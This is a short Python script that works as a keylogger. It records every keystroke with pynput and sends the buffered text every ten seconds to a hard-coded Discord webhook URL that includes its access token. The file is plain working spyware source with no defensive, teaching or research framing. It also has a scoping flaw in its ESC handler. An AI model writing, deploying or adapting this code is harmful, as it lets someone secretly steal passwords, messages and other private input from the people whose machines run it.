import os
import json
import time
import hashlib
import requests
from pynput.keyboard import Key, Listener
from datetime import datetime

# Configuration
WEBHOOK_URL = "https://discord.com/api/webhooks/1579103735890845806/HpOMH6VU2SI6qDcFP8Fngh22T2ZPvLJ9muARS7fcQDo2SHDi1h2a_5H6esRv7_CcfGjV"

# Buffer for keystrokes
key_buffer = []
last_flush = time.time()
FLUSH_INTERVAL = 10  # seconds between sending to webhook

def send_to_discord(keys):
    """Send captured keystrokes to Discord webhook."""
    if not keys:
        return
    
    text = "".join(keys)
    payload = {
        "content": f"```{text}```"
    }
    
    try:
        response = requests.post(WEBHOOK_URL, json=payload, timeout=5)
        response.raise_for_status()
        return True
    except Exception as e:
        return False

def test_webhook():
    """Test if webhook is working."""
    try:
        response = requests.post(WEBHOOK_URL, json={"content": "Keylogger test message"}, timeout=5)
        response.raise_for_status()
        print("Webhook test: OK")
    except Exception as e:
        print(f"Webhook test failed: {e}")

def on_press(key):
    global key_buffer, last_flush
    
    try:
        char = key.char
        key_buffer.append(char)
    except AttributeError:
        key_buffer.append(f"[{key.name}]")
    
    # Flush buffer every FLUSH_INTERVAL seconds
    now = time.time()
    if now - last_flush > FLUSH_INTERVAL:
        send_to_discord(key_buffer)
        key_buffer = []
        last_flush = now

def on_release(key):
    # Stop on ESC
    if key == Key.esc:
        # Send remaining buffer
        send_to_discord(key_buffer)
        key_buffer = []
        return False

def main():
    test_webhook()
    print("Keylogger running. Press ESC to stop.")
    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

if __name__ == "__main__":
    main()
